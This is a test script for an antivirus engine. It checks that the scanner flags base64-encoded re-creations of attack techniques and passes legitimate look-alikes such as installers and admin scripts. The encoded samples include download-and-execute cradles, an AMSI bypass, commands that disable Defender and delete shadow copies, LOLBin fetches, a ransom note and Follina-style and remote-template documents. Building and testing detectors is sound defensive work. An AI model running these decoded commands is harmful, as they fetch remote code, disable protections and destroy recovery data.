'use strict';
// Engine self-test.
//  1. MALICIOUS samples (benign re-creations of real attack techniques) must be detected.
//  2. LEGITIMATE look-alikes (admin scripts, installers, security research, docs) must NOT be.
//  3. A large clean corpus is swept: any threat there is a false positive and fails the test.
// Samples are stored base64-encoded so this file itself does not trip other antivirus products.
const fs = require('fs');
const path = require('path');
const zlib = require('zlib');
const { Scanner } = require('../src/engine/scanner');
const definitions = require('../src/engine/definitions');

const MALICIOUS = {
  "eicar.com": "WDVPIVAlQEFQWzRcUFpYNTQoUF4pN0NDKTd9JEVJQ0FSLVNUQU5EQVJELUFOVElWSVJVUy1URVNULUZJTEUhJEgrSCo=",
  "cradle.ps1": "cG93ZXJzaGVsbCAtdyBoaWRkZW4gLWMgIklFWCAoTmV3LU9iamVjdCBOZXQuV2ViQ2xpZW50KS5Eb3dubG9hZFN0cmluZygnaHR0cHM6Ly9wYXN0ZWJpbi5jb20vcmF3L2FiYzEyMycpIg==",
  "encoded.bat": "cG93ZXJzaGVsbC5leGUgLU5vUCAtVyBIaWRkZW4gLUVuYyBTUUJGQUZnQUlBQW9BRTRBWlFCM0FDMEFUd0JpQUdvQVpRQmpBSFFBSUFCT0FHVUFkQUF1QUZjQVpRQmlBRU1BYkFCcEFHVUFiZ0IwQUNrQUxnQkVBRzhBZHdCdUFHd0Fid0JoQUdRQVV3QjBBSElBYVFCdUFHY0FLQUFuQUdnQWRBQjBBSEFBT2dBdkFDOEFOQUExQUM0QU1RQXpBQzRBTWdBeUFDNEFPUUF2QUhNQWRBQmhBR2NBWlFBeUFDNEFjQUJ6QURFQUp3QXBBQT09",
  "dropper.vbs": "U2V0IHggPSBDcmVhdGVPYmplY3QoIk1TWE1MMi5YTUxIVFRQIikKeC5PcGVuICJHRVQiLCJodHRwOi8vZXhhbXBsZS5pbnZhbGlkL3AuZXhlIixGYWxzZQp4LlNlbmQKU2V0IHMgPSBDcmVhdGVPYmplY3QoIkFET0RCLlN0cmVhbSIpCnMuT3BlbgpzLlR5cGUgPSAxCnMuV3JpdGUgeC5yZXNwb25zZUJvZHkKcy5TYXZlVG9GaWxlIENyZWF0ZU9iamVjdCgiV1NjcmlwdC5TaGVsbCIpLkV4cGFuZEVudmlyb25tZW50U3RyaW5ncygiJVRFTVAlIikgJiAiXHAuZXhlIiwgMgpDcmVhdGVPYmplY3QoIldTY3JpcHQuU2hlbGwiKS5SdW4gIiVURU1QJVxwLmV4ZSIsIDAsIEZhbHNl",
  "tamper.ps1": "U2V0LU1wUHJlZmVyZW5jZSAtRGlzYWJsZVJlYWx0aW1lTW9uaXRvcmluZyAkdHJ1ZQpBZGQtTXBQcmVmZXJlbmNlIC1FeGNsdXNpb25QYXRoICJDOlwi",
  "amsi.ps1": "W1JlZl0uQXNzZW1ibHkuR2V0VHlwZSgnU3lzdGVtLk1hbmFnZW1lbnQuQXV0b21hdGlvbi5BbXNpVXRpbHMnKS5HZXRGaWVsZCgnYW1zaUluaXRGYWlsZWQnLCdOb25QdWJsaWMsU3RhdGljJykuU2V0VmFsdWUoJG51bGwsJHRydWUp",
  "wipe.cmd": "dnNzYWRtaW4gZGVsZXRlIHNoYWRvd3MgL2FsbCAvcXVpZXQKYmNkZWRpdCAvc2V0IHtkZWZhdWx0fSByZWNvdmVyeWVuYWJsZWQgTm8=",
  "lolbin.cmd": "Y2VydHV0aWwgLXVybGNhY2hlIC1zcGxpdCAtZiBodHRwOi8vZXhhbXBsZS5pbnZhbGlkL3guZXhlICVURU1QJVx4LmV4ZQpzdGFydCAiIiAlVEVNUCVceC5leGU=",
  "squiblydoo.cmd": "cmVnc3ZyMzIgL3MgL24gL3UgL2k6aHR0cDovL2V4YW1wbGUuaW52YWxpZC9maWxlLnNjdCBzY3JvYmouZGxs",
  "HOW_TO_DECRYPT.txt": "QWxsIHlvdXIgZmlsZXMgaGF2ZSBiZWVuIGVuY3J5cHRlZCEgVG8gZ2V0IHRoZSBkZWNyeXB0aW9uIGtleSBzZW5kIDAuNSBiaXRjb2luIHRvIHRoZSB3YWxsZXQgYmVsb3cuIFlvdXIgcHJpdmF0ZSBrZXkgd2lsbCBiZSBkZWxldGVkIGluIDcyIGhvdXJzLiBDb250YWN0OiBhYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5ejIzNDU2N2FiY2RlZmdoaWprbG1ub3BxcnN0dXZ3eC5vbmlvbg==",
  "invoice.pdf.exe": "TVoAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==",
  "update.hta": "PGh0YTphcHBsaWNhdGlvbiBpZD0idSIvPjxzY3JpcHQgbGFuZ3VhZ2U9IlZCU2NyaXB0Ij5DcmVhdGVPYmplY3QoIldTY3JpcHQuU2hlbGwiKS5SdW4gInBvd2Vyc2hlbGwgLXcgaGlkZGVuIC1jIElFWCAoaXdyIGh0dHA6Ly9leGFtcGxlLmludmFsaWQvYSkiLCAwPC9zY3JpcHQ+",
  "autorun.inf": "W2F1dG9ydW5dCm9wZW49UkVDWUNMRVJcUy0xLTUtMjFcc3ZjaDBzdC5leGUKc2hlbGxcb3Blblxjb21tYW5kPVJFQ1lDTEVSXFMtMS01LTIxXHN2Y2gwc3QuZXhlCmFjdGlvbj1PcGVuIGZvbGRlciB0byB2aWV3IGZpbGVzCg==",
};

const LEGITIMATE = {
  "choco-install.ps1": "U2V0LUV4ZWN1dGlvblBvbGljeSBCeXBhc3MgLVNjb3BlIFByb2Nlc3MgLUZvcmNlOyBbU3lzdGVtLk5ldC5TZXJ2aWNlUG9pbnRNYW5hZ2VyXTo6U2VjdXJpdHlQcm90b2NvbCA9IDMwNzI7IGlleCAoKE5ldy1PYmplY3QgU3lzdGVtLk5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwczovL2NvbW11bml0eS5jaG9jb2xhdGV5Lm9yZy9pbnN0YWxsLnBzMScpKQ==",
  "scoop-install.ps1": "U2V0LUV4ZWN1dGlvblBvbGljeSAtRXhlY3V0aW9uUG9saWN5IFJlbW90ZVNpZ25lZCAtU2NvcGUgQ3VycmVudFVzZXIKaXJtIGdldC5zY29vcC5zaCB8IGlleA==",
  "intranet-deploy.ps1": "aWV4IChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vMTAuMC4wLjE1L2RlcGxveS9zZXR1cC5wczEnKQ==",
  "hidden-task.bat": "cG93ZXJzaGVsbC5leGUgLU5vUHJvZmlsZSAtV2luZG93U3R5bGUgSGlkZGVuIC1FbmNvZGVkQ29tbWFuZCBSd0JsQUhRQUxRQkVBR0VBZEFCbEFDQUFmQUFnQUU4QWRRQjBBQzBBUmdCcEFHd0FaUUFnQUNJQUpBQmxBRzRBZGdBNkFGUUFSUUJOQUZBQVhBQm9BR1VBWVFCeUFIUUFZZ0JsQUdFQWRBQXVBSFFBZUFCMEFDSUFPd0FnQUVjQVpRQjBBQzBBVXdCbEFISUFkZ0JwQUdNQVpRQWdBSHdBSUFCUEFIVUFkQUF0QUU0QWRRQnNBR3dB",
  "autorun.inf": "W2F1dG9ydW5dCm9wZW49c2V0dXAuZXhlCmljb249c2V0dXAuZXhlLDAKbGFiZWw9UHJvZHVjdCBJbnN0YWxsYXRpb24gQ0QK",
  "threat-report.html": "PGh0bWw+PGJvZHk+PGgxPlRocmVhdCByZXBvcnQ6IExvY2tCaXQgMy4wPC9oMT48cD5WaWN0aW1zIGZpbmQgUmVzdG9yZS1NeS1GaWxlcy50eHQgYW5kIGZpbGVzIHJlbmFtZWQgdG8gLmxvY2tiaXQuIFRoZSBub3RlIHJlYWRzOiAiQWxsIHlvdXIgZmlsZXMgaGF2ZSBiZWVuIGVuY3J5cHRlZC4gUGF5IGluIGJpdGNvaW4gdG8gZ2V0IHRoZSBkZWNyeXB0aW9uIGtleS4iPC9wPjwvYm9keT48L2h0bWw+",
  "cobaltstrike.yar": "cnVsZSBDb2JhbHRTdHJpa2VfQmVhY29uIHsgc3RyaW5nczogJGEgPSAiUmVmbGVjdGl2ZUxvYWRlciIgJGIgPSAiYmVhY29uLmRsbCIgJGMgPSAiYmVhY29uLng2NC5kbGwiICRkID0gIiVzIGFzICVzXFwlczogJWQiIGNvbmRpdGlvbjogMiBvZiB0aGVtIH0=",
  "config.json": "eyJhdXRvc2F2ZSI6dHJ1ZSwiZG9uYXRlLWxldmVsIjoxLCJjcHUiOnsiZW5hYmxlZCI6dHJ1ZX0sInJhbmRvbXgiOnsibW9kZSI6ImF1dG8ifSwicG9vbHMiOlt7InVybCI6InN0cmF0dW0rdGNwOi8vcG9vbC5leGFtcGxlOjMzMzMiLCJ1c2VyIjoieG1yaWcifV19",
  "hunt-mimikatz.ps1": "IyBEZXRlY3QgbWltaWthdHo6IHNla3VybHNhOjpsb2dvbnBhc3N3b3JkcywgbHNhZHVtcDo6c2FtLCBnZW50aWxraXdpIHN0cmluZ3MgaW4gcHJvY2VzcyBjb21tYW5kIGxpbmVzCkdldC1XaW5FdmVudCAtTG9nTmFtZSBTZWN1cml0eSB8IFdoZXJlLU9iamVjdCB7ICRfLk1lc3NhZ2UgLW1hdGNoICJtaW1pa2F0enxzZWt1cmxzYSIgfQ==",
  "vss-maintenance.cmd": "UkVNIHdlZWtseSBjbGVhbnVwIG9mIHRoZSBvbGRlc3QgcmVzdG9yZSBwb2ludAp2c3NhZG1pbiBkZWxldGUgc2hhZG93cyAvZm9yPUM6IC9vbGRlc3QgL3F1aWV0",
  "build-speedup.ps1": "IyBkZXYgYm94OiBwYXVzZSByZWFsdGltZSBzY2FubmluZyBkdXJpbmcgdGhlIGJ1aWxkClNldC1NcFByZWZlcmVuY2UgLURpc2FibGVSZWFsdGltZU1vbml0b3JpbmcgJHRydWUKbXNidWlsZCAvbQpTZXQtTXBQcmVmZXJlbmNlIC1EaXNhYmxlUmVhbHRpbWVNb25pdG9yaW5nICRmYWxzZQ==",
  "corp-updater.vbs": "U2V0IHggPSBDcmVhdGVPYmplY3QoIk1TWE1MMi5YTUxIVFRQIikKeC5PcGVuICJHRVQiLCJodHRwczovL2ludHJhbmV0LmV4YW1wbGUuY29tL3Rvb2xzL3NldHVwLmV4ZSIsRmFsc2UKeC5TZW5kClNldCBzID0gQ3JlYXRlT2JqZWN0KCJBRE9EQi5TdHJlYW0iKQpzLk9wZW4Kcy5UeXBlID0gMQpzLldyaXRlIHgucmVzcG9uc2VCb2R5CnMuU2F2ZVRvRmlsZSAic2V0dXAuZXhlIiwgMgpDcmVhdGVPYmplY3QoIldTY3JpcHQuU2hlbGwiKS5SdW4gInNldHVwLmV4ZSIsIDEsIFRydWU=",
  "amsi-notes.ps1": "IyBBbXNpVXRpbHMgZXhwb3NlcyB0aGUgYW1zaUluaXRGYWlsZWQgZmllbGQ7IEFtc2lTY2FuQnVmZmVyIGlzIGV4cG9ydGVkIGJ5IGFtc2kuZGxsLgpXcml0ZS1Ib3N0ICJDaGVja2luZyBBTVNJIHByb3ZpZGVyIHJlZ2lzdHJhdGlvbiI=",
  "print-form.pdf": "JVBERi0xLjQKMSAwIG9iaiA8PCAvVHlwZSAvQ2F0YWxvZyAvT3BlbkFjdGlvbiA8PCAvUyAvSmF2YVNjcmlwdCAvSlMgKHRoaXMucHJpbnQoe2JVSTp0cnVlfSk7KSA+PiA+PiBlbmRvYmoKJSVFT0Y=",
  "eicar-docs.txt": "VG8gdGVzdCB5b3VyIGFudGl2aXJ1cywgY3JlYXRlIGEgZmlsZSBjb250YWluaW5nOiBYNU8hUCVAQVBbNFxQWlg1NChQXik3Q0MpN30kRUlDQVItU1RBTkRBUkQtQU5USVZJUlVTLVRFU1QtRklMRSEkSCtIKiBhbmQgc2F2ZSBpdCBhcyBlaWNhci5jb20u",
  "notes.txt.lnk.txt": "anVzdCBhIGZpbGUgd2l0aCBkb3RzIGluIGl0cyBuYW1l",
  "backup.zip.exe": "TVoAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==",
};

const dec = (b) => Buffer.from(b, 'base64');

function makeZip(entries) {
  const locals = []; const centrals = []; let off = 0;
  for (const [name, content] of entries) {
    const data = Buffer.from(content); const comp = zlib.deflateRawSync(data); const n = Buffer.from(name);
    const lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(8, 8);
    lh.writeUInt32LE(comp.length, 18); lh.writeUInt32LE(data.length, 22); lh.writeUInt16LE(n.length, 26);
    const ch = Buffer.alloc(46); ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt16LE(8, 10);
    ch.writeUInt32LE(comp.length, 20); ch.writeUInt32LE(data.length, 24); ch.writeUInt16LE(n.length, 28); ch.writeUInt32LE(off, 42);
    locals.push(lh, n, comp); centrals.push(ch, n); off += 30 + n.length + comp.length;
  }
  const cd = Buffer.concat(centrals); const e = Buffer.alloc(22); e.writeUInt32LE(0x06054b50, 0);
  e.writeUInt16LE(entries.length, 8); e.writeUInt16LE(entries.length, 10); e.writeUInt32LE(cd.length, 12); e.writeUInt32LE(off, 16);
  return Buffer.concat([...locals, cd, e]);
}

const root = path.join(__dirname, 'samples');
const malDir = path.join(root, 'malicious');
const benDir = path.join(root, 'legitimate');
fs.rmSync(root, { recursive: true, force: true });
fs.mkdirSync(malDir, { recursive: true });
fs.mkdirSync(benDir, { recursive: true });
for (const [n, c] of Object.entries(MALICIOUS)) fs.writeFileSync(path.join(malDir, n), dec(c));
for (const [n, c] of Object.entries(LEGITIMATE)) fs.writeFileSync(path.join(benDir, n), dec(c));
const rel = (t) => `<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${t}`;
fs.writeFileSync(path.join(malDir, 'archive.zip'), makeZip([['docs/readme.txt', 'hello'], ['docs/payload.com', dec(MALICIOUS['eicar.com'])]]));
fs.writeFileSync(path.join(malDir, 'follina.docx'), makeZip([['[Content_Types].xml', '<Types/>'], ['word/_rels/document.xml.rels', rel('oleObject') + '" Target="mhtml:http://example.invalid/x.html!x-usc:http://example.invalid/x.html ms-msdt:/id PCWDiagnostic" TargetMode="External"/></Relationships>']]));
fs.writeFileSync(path.join(malDir, 'template-ip.docx'), makeZip([['[Content_Types].xml', '<Types/>'], ['word/_rels/settings.xml.rels', rel('attachedTemplate') + '" Target="http://45.13.22.9/t.dotm" TargetMode="External"/></Relationships>']]));
fs.writeFileSync(path.join(benDir, 'corp-template.docx'), makeZip([['[Content_Types].xml', '<Types/>'], ['word/_rels/settings.xml.rels', rel('attachedTemplate') + '" Target="https://contoso.sharepoint.com/Templates/Corporate.dotm" TargetMode="External"/></Relationships>']]));
fs.writeFileSync(path.join(benDir, 'tools.zip'), makeZip([['readme.txt', 'Portable tools'], ['config.json', dec(LEGITIMATE['config.json'])]]));

(async () => {
  const defs = definitions.load(path.join(__dirname, '..', 'definitions'), path.join(root, '_userdefs'));
  console.log(`Definitions v${defs.version}: ${defs.ruleCount} rules, ${defs.signatureCount} signatures\n`);
  const scanner = new Scanner(defs, {});
  let fail = 0;

  console.log('MALICIOUS (must be detected)');
  for (const n of fs.readdirSync(malDir)) {
    const r = await scanner.scanFile(path.join(malDir, n));
    const ok = r.threats.length > 0;
    if (!ok) fail++;
    console.log(`  ${ok ? 'DETECTED ' : 'MISSED   '} ${n.padEnd(22)} ${r.threats.map((t) => t.name).join(', ')}`);
  }
  console.log('\nLEGITIMATE (must NOT be detected)');
  for (const n of fs.readdirSync(benDir)) {
    const r = await scanner.scanFile(path.join(benDir, n));
    const ok = r.threats.length === 0;
    if (!ok) fail++;
    console.log(`  ${ok ? 'CLEAN    ' : 'FALSE+   '} ${n.padEnd(22)} ${r.threats.map((t) => t.name).join(', ')}${r.suspicious.length ? `  (suspicious, report-only: ${r.suspicious[0].name})` : ''}`);
  }
  const benignCmd = 'powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ' + Buffer.from('Get-Date', 'utf16le').toString('base64');
  const malCmd = 'powershell -nop -w hidden -enc ' + Buffer.from("IEX (New-Object Net.WebClient).DownloadString('https://pastebin.com/raw/x')", 'utf16le').toString('base64');
  const c1 = scanner.scanCommandLine(benignCmd, 'benign').threats.length === 0;
  const c2 = scanner.scanCommandLine(malCmd, 'malicious').threats.length > 0;
  const c3 = scanner.scanCommandLine('powershell -c "irm get.scoop.sh | iex"', 'scoop').threats.length === 0;
  if (!c1 || !c2 || !c3) fail++;
  console.log(`\nCOMMAND LINES  benign-hidden-encoded: ${c1 ? 'CLEAN' : 'FALSE+'}  scoop-install: ${c3 ? 'CLEAN' : 'FALSE+'}  malicious-encoded: ${c2 ? 'DETECTED' : 'MISSED'}`);

  // Clean corpus sweep (default: node_modules + this repository's own source & definitions).
  const roots = process.argv.slice(2).length ? process.argv.slice(2) : ['node_modules', 'src', 'definitions', 'build', 'README.md'].map((p) => path.join(__dirname, '..', p));
  let count = 0; let susp = 0; const fps = [];
  const walk = async (d) => {
    const st = await fs.promises.stat(d).catch(() => null);
    if (!st) return;
    if (st.isFile()) return check(d);
    for (const e of await fs.promises.readdir(d, { withFileTypes: true })) {
      const f = path.join(d, e.name);
      if (e.isDirectory()) await walk(f); else if (e.isFile()) await check(f);
    }
  };
  const check = async (f) => {
    count++;
    const r = await scanner.scanFile(f).catch(() => null);
    if (!r) return;
    if (r.threats.length) fps.push(`${f}: ${r.threats.map((t) => `${t.name} [${t.details.join('; ')}]`).join(', ')}`);
    susp += r.suspicious.length;
  };
  for (const r of roots) await walk(r);
  console.log(`\nCLEAN CORPUS   ${count} files (all types) scanned: ${fps.length} false positives, ${susp} report-only suspicious items`);
  fps.slice(0, 30).forEach((f) => console.log('  FALSE+ ' + f));
  console.log(fail || fps.length ? '\nFAILED' : '\nPASSED');
  process.exit(fail || fps.length ? 1 : 0);
})();
